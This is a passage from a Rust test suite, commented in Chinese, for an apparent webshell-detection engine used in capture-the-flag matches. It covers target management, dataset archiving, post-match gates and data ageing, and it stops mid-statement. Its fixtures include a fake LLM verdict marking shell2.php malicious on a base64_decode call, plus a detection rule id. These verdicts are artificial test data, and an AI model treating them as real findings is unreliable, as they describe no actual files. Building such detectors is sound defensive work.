        .filter_map(|e| e.ok())
        .filter(|e| e.file_type().map(|t| t.is_dir()).unwrap_or(false))
        .map(|e| e.file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

/// archives/ 下全部归档代戳（升序；目录缺席 = 空）。
fn archive_stamps(env: &TestEnv) -> Vec<u64> {
    let dir = paths_of(env).archives_dir();
    if !dir.exists() {
        return Vec::new();
    }
    let mut stamps: Vec<u64> = std::fs::read_dir(&dir)
        .unwrap_or_else(|e| panic!("读 archives 失败: {e}"))
        .filter_map(|e| e.ok())
        .filter_map(|e| {
            e.file_name()
                .to_string_lossy()
                .into_owned()
                .parse::<u64>()
                .ok()
        })
        .collect();
    stamps.sort_unstable();
    stamps
}

fn read_json(path: &Path) -> serde_json::Value {
    let raw = std::fs::read_to_string(path)
        .unwrap_or_else(|e| panic!("读取 {} 失败: {e}", path.display()));
    serde_json::from_str(&raw).unwrap_or_else(|e| panic!("{} 不是合法 JSON: {e}", path.display()))
}

/// 事件文件现行代内容（逐行 JSON；缺席 = 空）。
fn read_event_lines(env: &TestEnv) -> Vec<serde_json::Value> {
    let path = paths_of(env).events_file();
    if !path.exists() {
        return Vec::new();
    }
    std::fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("读事件文件失败: {e}"))
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str(l).unwrap_or_else(|e| panic!("事件行不可解: {e}")))
        .collect()
}

/// 有界等后台线程收尾再 join（不留悬挂线程动临时目录）。
fn join_bounded<T>(handle: std::thread::JoinHandle<T>) -> T {
    assert!(
        wait_until(|| handle.is_finished(), Duration::from_secs(10)),
        "后台线程未在时限内收尾"
    );
    handle.join().expect("后台线程不应 panic")
}

/// 在册议题总数（issue_counts 按状态聚类——总数取册长）。
fn issue_total(engine: &Engine) -> usize {
    engine.with_issues(|s| s.all().len())
}

fn event_for<'a>(events: &'a [serde_json::Value], issue_id: &str) -> &'a serde_json::Value {
    events
        .iter()
        .find(|e| e["payload"]["issue_id"] == issue_id)
        .unwrap_or_else(|| panic!("缺议题 {issue_id} 的 judge.confirmed 事件"))
}

/// 发起扫描并等到 completed（主链路助手——断言 completed 防静默降级）。
fn scan_sync(engine: &Arc<Engine>) -> serde_json::Value {
    let id = engine.start_scan(None).expect("扫描应发起");
    let record = wait_scan_done(engine, &id);
    assert_eq!(
        record["status"],
        crate::model::scan_status::COMPLETED,
        "{record}"
    );
    record
}

/// 恶意信封（verdict=malicious——judge.confirmed 新近确认链用）。
const MALICIOUS_ENVELOPE: &str = r#"{"content":"{\"entry\":\"POST /u.php\",\"location\":\"shell2.php:1\",\"encoding\":\"base64\",\"verdict\":\"malicious\",\"confidence\":0.93,\"reason\":\"动态解码调用（恶意）\",\"evidence\":[{\"line\":1,\"snippet\":\"base64_decode\"}],\"suggestion\":\"probe\"}","model":"fake-model","usage":{"input_tokens":5,"output_tokens":3}}"#;

extern "C" fn fake_llm_malicious(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let s = CString::new(MALICIOUS_ENVELOPE).unwrap();
    unsafe { *out = s.into_raw() };
    0
}

/// 手术闸测试专用闸 + 串行锁（与既有 LLM_GATE 分离——并行测试互不踩闸）。
static SURGERY_LOCK: parking_lot::Mutex<()> = parking_lot::Mutex::new(());
static SURGERY_GATE: AtomicBool = AtomicBool::new(false);

extern "C" fn fake_llm_surgery_gated(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let deadline = Instant::now() + Duration::from_secs(10);
    while Instant::now() < deadline {
        if SURGERY_GATE.load(Ordering::SeqCst) {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    let s = CString::new(OK_ENVELOPE).unwrap();
    unsafe { *out = s.into_raw() };
    0
}

/// 目标注册表面全链：接入/选定/禁用/启用/移除终态 + 本机锚点硬闸 +
/// 重启装载身份持久。
#[test]
fn target_lifecycle_and_local_guards() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());

    // 首装：只有本机锚点，且是当前目标。
    let items = engine.target_list()["targets"].as_array().unwrap().clone();
    assert_eq!(items.len(), 1, "首装只有本机锚点");
    assert_eq!(items[0]["target_id"], crate::model::LOCAL_TARGET_ID);
    assert_eq!(items[0]["status"], crate::model::target_status::ACTIVE);
    assert_eq!(items[0]["is_current"], true);
    assert_eq!(engine.current_target(), crate::model::LOCAL_TARGET_ID);

    // 接入远端目标（名称/主机首尾空白去净）。
    let t = engine.target_add("  TeamA  ", "  10.0.0.1:80  ").unwrap();
    assert!(t.target_id.starts_with("tgt-"));
    assert_eq!(t.name, "TeamA");
    assert_eq!(t.host, "10.0.0.1:80");
    assert_eq!(t.status, crate::model::target_status::ACTIVE);
    assert_eq!(t.direction, crate::model::direction::WEB);
    assert_eq!(
        engine.current_target(),
        crate::model::LOCAL_TARGET_ID,
        "接入不改当前目标"
    );

    // 拒绝面：重名 / 空名 / 全空白名 / 空 host。
    let dup = engine.target_add("TeamA", "1.2.3.4").unwrap_err();
    assert!(dup.contains("重名") && dup.contains("TeamA"), "{dup}");
    let empty_name = engine.target_add("", "1.2.3.4").unwrap_err();
    assert!(empty_name.contains("名称"), "{empty_name}");
    let blank_name = engine.target_add("   ", "1.2.3.4").unwrap_err();
    assert!(blank_name.contains("名称"), "{blank_name}");
    let empty_host = engine.target_add("TeamB", "").unwrap_err();
    assert!(empty_host.contains("host"), "{empty_host}");

    // 选定远端后文件级扫描诚实拒（远端走侦察面，批次三接线）。
    let sel = engine.target_select(&t.target_id).unwrap();
    assert_eq!(sel, t.target_id);
    let e1 = engine.start_scan(None).unwrap_err();
    assert!(e1.contains("本机"), "{e1}");
    let e2 = engine.start_scan(None).unwrap_err();
    assert!(e2.contains("本机"), "{e2}");
    assert!(
        engine.running_snapshot().is_none(),
        "拒绝路径不留 running 槽"
    );

    // 选回本机 → 扫描照常（议题归属本机）。
    engine.target_select(crate::model::LOCAL_TARGET_ID).unwrap();
    scan_sync(&engine);
    assert_eq!(
        issue_by_path(&engine, "shell1.php").unwrap().target_id,
        crate::model::LOCAL_TARGET_ID
    );

    // 本机锚点硬闸：禁用/移除全部拒（点名本机）；不存在目标诚实报缺。
    let dis = engine
        .target_disable(crate::model::LOCAL_TARGET_ID)
        .unwrap_err();
    assert!(dis.contains("本机"), "{dis}");
    let rem = engine
        .target_remove(crate::model::LOCAL_TARGET_ID)
        .unwrap_err();
    assert!(rem.contains("本机"), "{rem}");
    let ghost = "tgt-nope";
    for msg in [
        engine.target_disable(ghost).unwrap_err(),
        engine.target_enable(ghost).unwrap_err(),
        engine.target_remove(ghost).unwrap_err(),
        engine.target_select(ghost).unwrap_err(),
    ] {
        assert!(msg.contains("不存在"), "{msg}");
    }
    engine.target_enable(crate::model::LOCAL_TARGET_ID).unwrap();

    // 禁用 → 册长不变（disabled 不出册但留册）→ 仍可选定 → 启用回 ACTIVE（幂等）。
    engine.target_disable(&t.target_id).unwrap();
    assert_eq!(engine.target_list()["targets"].as_array().unwrap().len(), 2);
    assert_eq!(
        engine.targets.lock().by_id(&t.target_id).unwrap().status,
        crate::model::target_status::DISABLED
    );
    engine.target_select(&t.target_id).unwrap();
    engine.target_enable(&t.target_id).unwrap();
    engine.target_enable(&t.target_id).unwrap();
    assert_eq!(
        engine.targets.lock().by_id(&t.target_id).unwrap().status,
        crate::model::target_status::ACTIVE
    );

    // 移除 = 终态：current 复位本机、出册但注册表留 REMOVED 身份；
    // select/enable 拒绝并指向 target_add；同名重接生成新 id。
    engine.target_select(&t.target_id).unwrap();
    let removed = engine.target_remove(&t.target_id).unwrap();
    assert_eq!(removed.status, crate::model::target_status::REMOVED);
    assert_eq!(
        engine.current_target(),
        crate::model::LOCAL_TARGET_ID,
        "移除后 current 复位"
    );
    assert_eq!(engine.target_list()["targets"].as_array().unwrap().len(), 1);
    assert!(
        engine.targets.lock().by_id(&t.target_id).is_some(),
        "身份留注册表"
    );
    let sel_err = engine.target_select(&t.target_id).unwrap_err();
    assert!(sel_err.contains("已移除"), "{sel_err}");
    let en_err = engine.target_enable(&t.target_id).unwrap_err();
    assert!(
        en_err.contains("已移除") && en_err.contains("target_add"),
        "{en_err}"
    );
    let t2 = engine.target_add("TeamA", "10.0.0.9").unwrap();
    assert_ne!(t2.target_id, t.target_id, "同名重接是新身份");

    // 重启装载：身份持久——旧 id 仍 REMOVED、新 id 在册、current 复位本机。
    let again = engine_at(&env, Some(fake_llm_success), no_estop());
    assert_eq!(again.current_target(), crate::model::LOCAL_TARGET_ID);
    assert_eq!(again.target_list()["targets"].as_array().unwrap().len(), 2);
    assert_eq!(
        again.targets.lock().by_id(&t.target_id).unwrap().status,
        crate::model::target_status::REMOVED
    );
}

/// 数据集生命周期全链：idle → 开赛归档 → 赛后闸 → 再开赛换代 → 新树。
#[test]
fn dataset_lifecycle_chain_and_postmatch_gates() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let p = paths_of(&env);

    // 首装数据集：idle / 无赛季标签 / 无结束边界 / keep 3 / 无史 / 盘上无文件。
    let idle = engine.dataset_status();
    assert_eq!(idle["state"], crate::model::dataset_state::IDLE);
    assert_eq!(idle["match_over"], false);
    assert!(idle.get("season_label").is_none());
    assert!(idle.get("match_end_ms").is_none());
    assert_eq!(idle["keep_archives"], 3);
    assert_eq!(idle["history"].as_array().unwrap().len(), 0);
    assert!(!p.dataset_file().exists(), "idle 数据集不落盘");
    assert!(!p.archives_dir().exists());

    // idle 态照样能扫（赛后闸只关开赛面）。
    scan_sync(&engine);
    let old_strong = issue_by_path(&engine, "shell1.php").unwrap();
    let old_obf = issue_by_path(&engine, "shell2.php").unwrap();

    // idle 态归档诚实拒。
    let err = engine.dataset_archive().unwrap_err();
    assert!(
        err.contains("仅 live 态可归档") && err.contains("idle"),
        "{err}"
    );
    assert!(!p.archives_dir().exists());

    // 开赛（首赛季）：旧数据集整体归档 → live 态 + 空树。
    let live = engine.dataset_init(Some("  season-1  "), None).unwrap();
    assert_eq!(live["state"], crate::model::dataset_state::LIVE);
    assert_eq!(live["season_label"], "season-1", "标签去首尾空白");
    let stamps = archive_stamps(&env);
    assert_eq!(stamps.len(), 1, "归档一代");
    let hist = live["history"].as_array().unwrap();
    assert_eq!(hist.len(), 1);
    assert_eq!(hist[0]["action"], "init");
    assert_eq!(
        hist[0]["note"],
        format!("旧数据集归档于 archives/{}", stamps[0])
    );
    assert!(engine.issue_counts().is_empty(), "换代后册空");
    assert_eq!(engine.cache_entries(), 0);
    assert_eq!(engine.usage_today().input_tokens, 0);
    assert!(engine.scan_history().unwrap().is_empty());
    assert!(engine.last_scan_record().is_none());
    assert!(p.dataset_file().is_file(), "live 数据集写透");

    // 归档副本自描述 + 结构完整（idle 树的议题/研判/扫描/缓存都在）。
    let slot = p.archives_dir().join(stamps[0].to_string());
    let copy = read_json(&slot.join("dataset.json"));
    assert_eq!(copy["state"], crate::model::dataset_state::ARCHIVED);
    assert!(copy.get("season_label").is_none(), "idle 树无赛季标签");
    assert_eq!(copy["keep_archives"], 3);
    let ch = copy["history"].as_array().unwrap();
    assert_eq!(ch.len(), 1);
    assert_eq!(ch[0]["action"], "archive");
    assert!(
        ch[0]["note"].as_str().unwrap().contains("原态 idle"),
        "{}",
        ch[0]["note"]
    );
    for d in ["issues", "analysis", "scans", "cache"] {
        assert!(slot.join(d).is_dir(), "归档副本缺 {d} 目录");
    }
    assert!(
        slot.join("issues")
            .join(format!("{}.json", old_strong.issue_id))
            .is_file()
    );
    assert!(
        slot.join("analysis")
            .join(format!("{}.json", old_obf.issue_id))
            .is_file()
    );
    assert!(subdirs(&slot).contains(&"issues".to_string()));

    // 新赛季首扫（假宿主确定性——shell2 走 LLM）。
    let r2 = scan_sync(&engine);
    assert_eq!(r2["stats"]["issues_new"], 2);
    assert_eq!(engine.llm_calls.load(Ordering::SeqCst), 2);
    let new_strong = issue_by_path(&engine, "shell1.php").unwrap();
    assert_ne!(new_strong.issue_id, old_strong.issue_id, "换代是新身份");
    assert_eq!(engine.cache_entries(), 1);

    // 接一个目标再归档：显式归档入档 + 转 archived（只读面照常）。
    let team_b = engine.target_add("TeamB", "10.0.0.2").unwrap();
    let archived = engine.dataset_archive().unwrap();
    assert_eq!(archived["state"], crate::model::dataset_state::ARCHIVED);
    assert_eq!(archived["season_label"], "season-1");
    assert_eq!(archive_stamps(&env).len(), 1, "显式归档不新增代——树留原位");
    assert_eq!(
        engine.issue_counts()[crate::model::issue_status::ANALYZED],
        2,
        "只读面照常"
    );
    let ds = read_json(&p.dataset_file());
    let acts: Vec<&str> = ds["history"]
        .as_array()
        .unwrap()
        .iter()
        .map(|h| h["action"].as_str().unwrap())
        .collect();
    assert_eq!(acts, vec!["init", "archive"]);
    assert_eq!(ds["season_label"], "season-1");
    assert_eq!(ds["state"], crate::model::dataset_state::ARCHIVED);

    // 赛后闸：写面六处全关（调度自动停语义）。
    let calls = engine.llm_calls.load(Ordering::SeqCst);
    assert!(engine.start_scan(None).unwrap_err().contains("赛后"));
    assert!(
        engine
            .rejudge_issue(&new_strong.issue_id)
            .unwrap_err()
            .contains("赛后")
    );
    assert!(
        engine
            .target_add("TeamC", "10.0.0.3")
            .unwrap_err()
            .contains("赛后")
    );
    assert!(
        engine
            .target_disable(&team_b.target_id)
            .unwrap_err()
            .contains("赛后")
    );
    assert!(
        engine
            .target_enable(&team_b.target_id)
            .unwrap_err()
            .contains("赛后")
    );
    assert!(
        engine
            .target_remove(&team_b.target_id)
            .unwrap_err()
            .contains("赛后")
    );
    assert_eq!(
        engine.llm_calls.load(Ordering::SeqCst),
        calls,
        "闸后零 LLM 消耗"
    );
    assert!(engine.running_snapshot().is_none());
    let again_err = engine.start_scan(None).unwrap_err();
    assert!(
        again_err.contains("赛后") && !again_err.contains("引擎忙"),
        "{again_err}"
    );
    assert_eq!(
        engine
            .targets
            .lock()
            .by_id(&team_b.target_id)
            .unwrap()
            .status,
        crate::model::target_status::ACTIVE,
        "赛后闸拦的是动作不是对象——目标不被改态"
    );

    // 闸外动作照常：反馈 / 选定 / 数据集管理。
    let fb = engine
        .apply_operator_feedback(
            std::slice::from_ref(&new_strong.issue_id),
            crate::model::feedback_kind::FALSE_POSITIVE,
            "赛后复盘",
        )
        .unwrap();
    assert!(!fb.is_empty());
    assert_eq!(fb[0]["idempotent"], false);
    engine.target_select(crate::model::LOCAL_TARGET_ID).unwrap();
    let cleared = engine.dataset_clear(None).unwrap();
    assert_eq!(cleared["removed"], 0, "仅一代不裁剪");
    assert_eq!(cleared["kept"], 1);

    // archived 态归档再拒（文本点名 archived）；史不动。
    let err2 = engine.dataset_archive().unwrap_err();
    assert!(
        err2.contains("仅 live 态可归档") && err2.contains("archived"),
        "{err2}"
    );
    assert_eq!(
        read_json(&p.dataset_file())["history"]
            .as_array()
            .unwrap()
            .len(),
        2
    );

    // 二代开赛：keep 跨 init 携带；上代树入档但显式归档过的不重复补记。
    let live2 = engine.dataset_init(Some("season-2"), None).unwrap();
    assert_eq!(live2["state"], crate::model::dataset_state::LIVE);
    assert_eq!(live2["keep_archives"], 3);
    let stamps2 = archive_stamps(&env);
    assert_eq!(stamps2.len(), 2);
    assert!(stamps2[1] > stamps2[0], "代戳单调递增");
    let hist2 = live2["history"].as_array().unwrap();
    assert_eq!(
        hist2[0]["note"],
        format!("旧数据集归档于 archives/{}", stamps2[1])
    );
    let copy1 = read_json(
        &p.archives_dir()
            .join(stamps2[0].to_string())
            .join("dataset.json"),
    );
    assert_eq!(
        copy1["history"].as_array().unwrap().len(),
        1,
        "第一代史不被动"
    );
    let copy2 = read_json(
        &p.archives_dir()
            .join(stamps2[1].to_string())
            .join("dataset.json"),
    );
    let acts2: Vec<&str> = copy2["history"]
        .as_array()
        .unwrap()
        .iter()
        .map(|h| h["action"].as_str().unwrap())
        .collect();
    assert_eq!(acts2, vec!["init", "archive"], "显式归档过的树不重复补记");
    assert_eq!(copy2["season_label"], "season-1");
    assert_eq!(copy2["state"], crate::model::dataset_state::ARCHIVED);
    assert!(
        p.archives_dir()
            .join(stamps2[1].to_string())
            .join("issues")
            .join(format!("{}.json", new_strong.issue_id))
            .is_file()
    );
    assert!(
        p.archives_dir()
            .join(stamps2[1].to_string())
            .join("targets.json")
            .is_file()
    );

    // 换代后：live 空树 + 本机锚点 + 事件从头计。
    assert!(engine.issue_counts().is_empty());
    assert_eq!(engine.target_list()["targets"].as_array().unwrap().len(), 1);
    assert_eq!(engine.current_target(), crate::model::LOCAL_TARGET_ID);
    assert_eq!(engine.events.seq_now(), 0, "事件 seq 换代从头计数");
    assert!(!p.events_file().exists());

    // 新赛季可扫。
    let r3 = scan_sync(&engine);
    assert_eq!(r3["stats"]["issues_new"], 2);
}

/// live 态再 init：归档副本补 archive 史（原态 live）；keep_archives 与
/// 结束边界跨 init 携带。
#[test]
fn dataset_init_from_live_marks_archive_copy_and_carries_keep() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let p = paths_of(&env);

    engine.dataset_init(Some("season-1"), None).unwrap();
    scan_sync(&engine);
    engine
        .dataset
        .lock()
        .update(|d| d.keep_archives = 5)
        .unwrap();
    assert_eq!(
        read_json(&p.dataset_file())["keep_archives"],
        5,
        "update 写透"
    );

    let end = crate::timeutil::now_ms() + 3_600_000;
    let live = engine.dataset_init(Some("season-2"), Some(end)).unwrap();
    assert_eq!(live["state"], crate::model::dataset_state::LIVE);
    assert_eq!(live["keep_archives"], 5, "keep 跨 init 携带");
    assert_eq!(live["match_end_ms"], end);
    let stamps = archive_stamps(&env);
    assert_eq!(stamps.len(), 1, "live 树入档一代");

    let copy = read_json(
        &p.archives_dir()
            .join(stamps[0].to_string())
            .join("dataset.json"),
    );
    assert_eq!(copy["state"], crate::model::dataset_state::ARCHIVED);
    assert_eq!(copy["season_label"], "season-1");
    assert_eq!(copy["keep_archives"], 5);
    let ch = copy["history"].as_array().unwrap();
    assert_eq!(ch.len(), 2, "init + archive 补记");
    assert_eq!(ch[0]["action"], "init");
    assert_eq!(ch[1]["action"], "archive");
    assert!(ch[1]["note"].as_str().unwrap().contains("原态 live"));

    assert_eq!(engine.dataset_status()["match_over"], false, "边界在未来");
    let cleared = engine.dataset_clear(None).unwrap();
    assert_eq!(cleared["removed"], 0);
    assert_eq!(cleared["kept"], 1);
}

/// 比赛结束边界（match_end_ms 已过）：调度写面全关、反馈照常、
/// 重入研判不启动。
#[test]
fn postmatch_boundary_gates_rejudge_and_requeue_not_feedback() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());

    engine
        .dataset_init(
            Some("season-1"),
            Some(crate::timeutil::now_ms() + 3_600_000),
        )
        .unwrap();
    scan_sync(&engine);
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    // 造「研判中断」态：shell2 置回 pending（裁决中断留白——重入研判的
    // 待研判面；完整扫描本会判到 analyzed）。
    let mut pending = obf.clone();
    pending.status = issue_status::PENDING.to_string();
    engine
        .with_issues_mut(|s| s.replace(pending.clone()))
        .unwrap();
    assert_eq!(
        engine.issue_counts()[issue_status::PENDING],
        1,
        "研判中断留白生效（shell2 pending、shell1 analyzed）"
    );

    // 边界刚过：live 态 + match_over。
    engine
        .dataset
        .lock()
        .update(|d| d.match_end_ms = Some(crate::timeutil::now_ms() - 1_000))
        .unwrap();
    assert_eq!(
        engine.dataset_status()["state"],
        crate::model::dataset_state::LIVE
    );
    assert_eq!(engine.dataset_status()["match_over"], true);

    // 调度写面三拒（边界文案）。
    assert!(engine.start_scan(None).unwrap_err().contains("边界已过"));
    assert!(
        engine
            .rejudge_issue(&obf.issue_id)
            .unwrap_err()
            .contains("边界已过")
    );
    assert!(
        engine
            .target_add("TeamX", "10.0.0.1")
            .unwrap_err()
            .contains("边界已过")
    );

    // 闸外：反馈照常（议题保持 pending——false_positive 不改状态）。
    let fb = engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::FALSE_POSITIVE,
            "赛后复盘",
        )
        .unwrap();
    assert_eq!(fb[0]["status"], issue_status::PENDING);
    assert_eq!(engine.issue_counts()[issue_status::PENDING], 1);
    assert_eq!(engine.target_list()["targets"].as_array().unwrap().len(), 1);

    // 重入研判不启动（待研判议题保持原状——零 LLM 消耗）。
    let engine2 = engine_at(&env, Some(fake_llm_success), no_estop());
    engine2.on_start();
    assert!(wait_until(
        || engine2.notes().iter().any(|n| n.contains("重入研判不启动")),
        Duration::from_secs(10)
    ));
    assert_eq!(engine2.llm_calls.load(Ordering::SeqCst), 0);
    let status = engine2.with_issues(|s| s.get(&obf.issue_id).unwrap().status.clone());
    assert_eq!(status, issue_status::PENDING);

    // 重新开赛 = 换代复位，扫描照常。
    engine2.dataset_init(Some("season-2"), None).unwrap();
    let r = scan_sync(&engine2);
    assert_eq!(r["stats"]["issues_new"], 2);
}

/// 数据集手术与扫描互斥：扫描在飞时 init/archive 拒、clear 不走闸照常、
/// 二次 start_scan 引擎忙；扫描收尾后手术放行。
#[test]
fn dataset_surgery_blocked_while_scanning() {
    let _serial = SURGERY_LOCK.lock();
    SURGERY_GATE.store(false, Ordering::SeqCst);
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_surgery_gated), no_estop());
    let p = paths_of(&env);

    // 发起扫描并卡在 LLM（闸关着）。
    let id = engine.start_scan(None).expect("扫描应发起");
    assert!(wait_until(
        || engine.llm_calls.load(Ordering::SeqCst) == 1,
        Duration::from_secs(10)
    ));
    assert!(engine.running_snapshot().is_some());

    // 手术两闸拒（扫描进行中）；archives 未动。
    assert!(
        engine
            .dataset_init(Some("s"), None)
            .unwrap_err()
            .contains("扫描进行中")
    );
    assert!(engine.dataset_archive().unwrap_err().contains("扫描进行中"));
    assert!(p.issues_dir().exists(), "手术未动树");
    assert!(!p.archives_dir().exists());
    let cleared = engine.dataset_clear(Some(0)).unwrap();
    assert_eq!(cleared["removed"], 0, "clear 不走手术闸");
    assert_eq!(cleared["kept"], 0, "clear 不走手术闸");

    // 同引擎互斥：二次发车拒。
    let busy = engine.start_scan(None).unwrap_err();
    assert!(busy.contains("引擎忙"), "{busy}");

    // 开闸 → 扫描收尾 → 手术放行。
    SURGERY_GATE.store(true, Ordering::SeqCst);
    let record = wait_scan_done(&engine, &id);
    assert_eq!(record["status"], crate::model::scan_status::COMPLETED);
    let live = engine.dataset_init(Some("season-1"), None).unwrap();
    assert_eq!(live["state"], crate::model::dataset_state::LIVE);
    assert_eq!(archive_stamps(&env).len(), 1);
    let r = scan_sync(&engine);
    assert_eq!(r["stats"]["issues_new"], 2);
}

/// 数据集手术与重入研判互斥（锁序：扫描闸 → judge_mutex）：手术等在飞
/// 重研判收尾才动树——旧树完整入档（含重研判追加的结论）。
#[test]
fn dataset_surgery_waits_for_inflight_rejudge() {
    let _serial = SURGERY_LOCK.lock();
    SURGERY_GATE.store(true, Ordering::SeqCst);
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_surgery_gated), no_estop());
    let p = paths_of(&env);

    scan_sync(&engine);
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    let before = engine.llm_calls.load(Ordering::SeqCst);

    // 关闸：重研判卡在 LLM（持 judge_mutex）。
    SURGERY_GATE.store(false, Ordering::SeqCst);
    let eng = engine.clone();
    let issue_id = obf.issue_id.clone();
    let rejudge = std::thread::spawn(move || eng.rejudge_issue(&issue_id));
    assert!(wait_until(
        || engine.llm_calls.load(Ordering::SeqCst) == before + 1,
        Duration::from_secs(10)
    ));
    assert!(engine.running_snapshot().is_none(), "重研判不占 running 槽");

    // 手术先拿扫描闸再等 judge_mutex——期间树不动、发车拒。
    let eng2 = engine.clone();
    let init = std::thread::spawn(move || eng2.dataset_init(Some("season-2"), None));
    assert!(wait_until(
        || engine.scanning.load(Ordering::SeqCst),
        Duration::from_secs(5)
    ));
    std::thread::sleep(Duration::from_millis(200));
    assert!(!init.is_finished(), "手术必须等重研判收尾");
    assert!(
        p.issues_dir()
            .join(format!("{}.json", obf.issue_id))
            .is_file(),
        "树未动"
    );
    assert!(!p.archives_dir().exists());
    let busy = engine.start_scan(None).unwrap_err();
    assert!(busy.contains("引擎忙"), "{busy}");

    // 开闸 → 重研判收尾 → 手术接棒。
    SURGERY_GATE.store(true, Ordering::SeqCst);
    let rj = join_bounded(rejudge).unwrap();
    assert_eq!(rj["stats"]["judged"], 1);
    let live = join_bounded(init).unwrap();
    assert_eq!(live["state"], crate::model::dataset_state::LIVE);
    let stamps = archive_stamps(&env);
    assert_eq!(stamps.len(), 1);
    let copy = read_json(
        &p.archives_dir()
            .join(stamps[0].to_string())
            .join("analysis")
            .join(format!("{}.json", obf.issue_id)),
    );
    assert_eq!(
        copy["conclusions"].as_array().unwrap().len(),
        2,
        "旧树带重研判结论"
    );
    assert!(engine.issue_counts().is_empty());
    assert_eq!(engine.cache_entries(), 0);
    assert_eq!(engine.usage_today().input_tokens, 0);
    assert!(
        !p.analysis_dir()
            .join(format!("{}.json", obf.issue_id))
            .exists(),
        "新树无旧研判"
    );
}

/// 数据换代后的陈旧候选：drain 在册过滤整条剔除（不落盘、不占预算），
/// 现役候选照常研判。
#[test]
fn stale_drain_candidates_dropped_after_surgery() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let p = paths_of(&env);

    scan_sync(&engine);
    let stale_id = issue_by_path(&engine, "shell2.php").unwrap().issue_id;
    engine.dataset_init(Some("season-2"), None).unwrap();
    let second = scan_sync(&engine);
    assert_eq!(second["stats"]["issues_new"], 2);
    let fresh = issue_by_path(&engine, "shell2.php").unwrap();
    assert_ne!(fresh.issue_id, stale_id, "换代是新身份");

    let before = engine.llm_calls.load(Ordering::SeqCst);
    let (profile, rules, prompt, config, root) = engine.judge_context().unwrap();
    let content = std::fs::read_to_string(env.scan_root.join("shell2.php")).unwrap();
    let real = candidate_from_issue(&fresh, &rules, &config, &content, fresh.content_md5.clone());
    let stale = Candidate {
        issue_id: stale_id.clone(),
        rel: fresh.path.clone(),
        md5: format!("stale-{}", fresh.content_md5),
        layer: fresh.layer.clone(),
        rule_id: fresh.rule_id.clone(),
        suggestion: "track".to_string(),
        evidence: None,
        excerpt: String::new(),
        excerpt_truncated: false,
    };

    assert!(engine.invalidate_cache(&fresh.content_md5).unwrap());
    let mut run = crate::model::ScanRun::new(&profile.profile_id, &root);
    let cancel = AtomicBool::new(false);
    engine.judge_drain(
        &mut run,
        &profile,
        &rules,
        &prompt,
        &config,
        vec![stale, real],
        &cancel,
    );

    assert_eq!(
        engine.llm_calls.load(Ordering::SeqCst),
        before + 1,
        "只有现役候选消耗 LLM"
    );
    assert_eq!(run.stats.judged, 1);
    assert_eq!(run.stats.judge_pending, 0, "陈旧候选在册过滤后不计预算");
    assert!(run.notes.is_empty(), "陈旧候选剔除不是故障——零注记");
    assert_eq!(engine.cache_entries(), 1, "只写现役候选的缓存");
    assert!(
        !p.analysis_dir().join(format!("{}.json", stale_id)).exists(),
        "不落盘"
    );
    let file = engine.analysis_file(&fresh.issue_id).unwrap().unwrap();
    assert_eq!(file.conclusions.len(), 2, "初扫 + 本轮");
}

/// TTL 老化全链：议题/研判/扫描/缓存/事件五面各老 1 留 1；注记诚实
/// （部分失败不吞成功）；快照可见；二次 sweep 全零。
#[test]
fn ttl_sweep_recycles_aged_data() {
    let env = make_env(Some(r#"{"engine":{"ttl_days":14}}"#));
    let p = paths_of(&env);
    p.ensure().unwrap();
    let now = crate::timeutil::now_ms();
    let aged = now - 15 * 86_400_000;

    // 种两议题（ ANALYZED——requeue 不碰）+ 各一份研判 + 各一条扫描记录。
    let mut issue_store = crate::store::IssueStore::load(&p.issues_dir());
    let mut seed_issue = |path: &str, md5: &str, scan: &str, updated: u64| -> crate::model::Issue {
        let mut issue = crate::model::Issue::new(
            crate::model::LOCAL_TARGET_ID,
            path,
            "s-eval-request",
            crate::rules::layer::STRONG,
            md5,
            scan,
        );
        issue.status = issue_status::ANALYZED.to_string();
        issue.first_seen_ms = updated;
        issue.updated_ms = updated;
        issue_store.replace(issue.clone()).unwrap();
        issue
    };
    let aged_issue = seed_issue("aged.php", "m-aged", "scan-aged", aged);
    let fresh_issue = seed_issue("fresh.php", "m-fresh", "scan-fresh", now);

    for (issue, at) in [(&aged_issue, aged), (&fresh_issue, now)] {
        let (fields, meta) = crate::judge::strong_direct(
            &issue.issue_id,
            &issue.path,
            "s-eval-request",
            None,
            "probe",
            "fp",
            at,
        );
        crate::store::AnalysisStore::new(&p.analysis_dir())
            .append(issue, crate::model::AnalysisRecord { fields, meta })
            .unwrap();
    }
    let scans = crate::store::ScanStore::new(&p.scans_dir());
    let mut aged_run = crate::model::ScanRun::new("sample-ctf", "/");
    aged_run.status = crate::model::scan_status::COMPLETED.to_string();
    aged_run.finished_ms = Some(aged);
    let mut fresh_run = crate::model::ScanRun::new("sample-ctf", "/");
    fresh_run.status = crate::model::scan_status::COMPLETED.to_string();
    fresh_run.finished_ms = Some(now);
    scans.save(&aged_run).unwrap();
    scans.save(&fresh_run).unwrap();

    // 缓存两条（新旧 md5 各一）+ 手写事件两行（一老一新）。
    let (mut cache, _) = crate::store::CacheStore::load(&p.cache_file());
    for (md5, at) in [("m-aged", aged), ("m-fresh", now)] {
        let (fields, meta) = crate::judge::strong_direct(
            "iss-x",
            "x.php",
            "s-eval-request",
            None,
            "probe",
            "fp",
            at,
        );
        cache
            .put(
                md5,
                crate::model::CacheEntry {
                    rules_fp: "fp".to_string(),
                    core: fields.core,
                    meta,
                },
            )
            .unwrap();
    }
    std::fs::write(
        p.events_file(),
        format!(
            "{}\n{}\n",
